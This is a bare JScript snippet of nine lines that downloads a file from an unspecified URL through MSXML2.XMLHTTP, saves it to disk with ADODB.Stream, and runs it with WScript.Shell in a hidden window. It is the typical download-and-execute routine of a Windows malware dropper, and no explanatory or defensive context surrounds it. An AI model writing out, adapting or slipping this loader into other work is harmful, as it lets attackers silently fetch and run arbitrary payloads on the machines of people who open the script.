var http = new ActiveXObject("MSXML2.XMLHTTP");
var stream = new ActiveXObject("ADODB.Stream");
var shell = new ActiveXObject("WScript.Shell");
http.open("GET", url, false);
http.send();
stream.Open();
stream.Write(http.ResponseBody);
stream.SaveToFile(path, 2);
shell.Run(path, 0);
